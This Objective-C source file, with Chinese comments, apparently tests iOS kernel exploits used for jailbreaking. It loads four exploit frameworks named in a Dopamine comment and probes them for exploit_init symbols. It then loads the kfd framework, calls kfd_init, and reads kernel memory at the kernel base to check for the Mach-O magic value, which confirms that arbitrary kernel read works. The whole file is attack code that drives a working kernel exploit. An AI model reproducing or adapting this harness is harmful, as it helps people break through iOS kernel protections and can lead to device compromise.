#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdio.h>
#include <string.h>

typedef uint64_t (*kfd_init_fn)(uint64_t, uint64_t, uint64_t, uint64_t);
typedef uint64_t (*kread64_fn)(uint64_t);

int main(int argc, char **argv) {
    @autoreleasepool {
        if (argc < 3) return 2;
        const char *dir = argv[1];
        const char *out = argv[2];
        FILE *fo = fopen(out, "w");
        if (!fo) return 4;
        // 1) Dopamine 前置四件：只探测符号 + 尝试 exploit_init（有则调）
        const char *fw[] = {
            "weightBufs.framework/weightBufs",
            "multicast_bytecopy.framework/multicast_bytecopy",
            "badRecovery.framework/badRecovery",
            "dmaFail.framework/dmaFail",
        };
        for (int i = 0; i < 4; i++) {
            char p[512]; snprintf(p, sizeof p, "%s/%s", dir, fw[i]);
            void *h = dlopen(p, RTLD_NOW | RTLD_LOCAL);
            if (!h) { fprintf(fo, "fw%d dlopen=0 %s\n", i, dlerror() ?: "?"); fflush(fo); continue; }
            void *ei = dlsym(h, "exploit_init");
            void *ed = dlsym(h, "exploit_deinit");
            fprintf(fo, "fw%d dlopen=1 exploit_init=%p deinit=%p\n", i, ei, ed); fflush(fo);
        }
        // 2) kfd landa
        char kp[512]; snprintf(kp, sizeof kp, "%s/kfd.framework/kfd", dir);
        void *hk = dlopen(kp, RTLD_NOW | RTLD_LOCAL);
        if (!hk) { fprintf(fo, "kfd dlopen=0 %s\n", dlerror() ?: "?"); fclose(fo); return 5; }
        kfd_init_fn kinit = (kfd_init_fn)dlsym(hk, "kfd_init");
        kread64_fn  kread = (kread64_fn)dlsym(hk, "kread64");
        if (!kinit || !kread) { fprintf(fo, "kfd sym=0\n"); fclose(fo); return 6; }
        fprintf(fo, "kfd sym=1\n"); fflush(fo);
        uint64_t inst = kinit(256, 2, 0, 0);
        fprintf(fo, "kfd init=%llx\n", (unsigned long long)inst); fflush(fo);
        if (!inst) { fclose(fo); return 7; }
        uint64_t m = kread(0xfffffff007004000ULL);
        fprintf(fo, "kread=%llx magic=%s\n", (unsigned long long)m, ((m & 0xffffffffULL) == 0xfeedfacfULL) ? "OK" : "NO");
        fflush(fo); fclose(fo);
        return 0;
    }
}
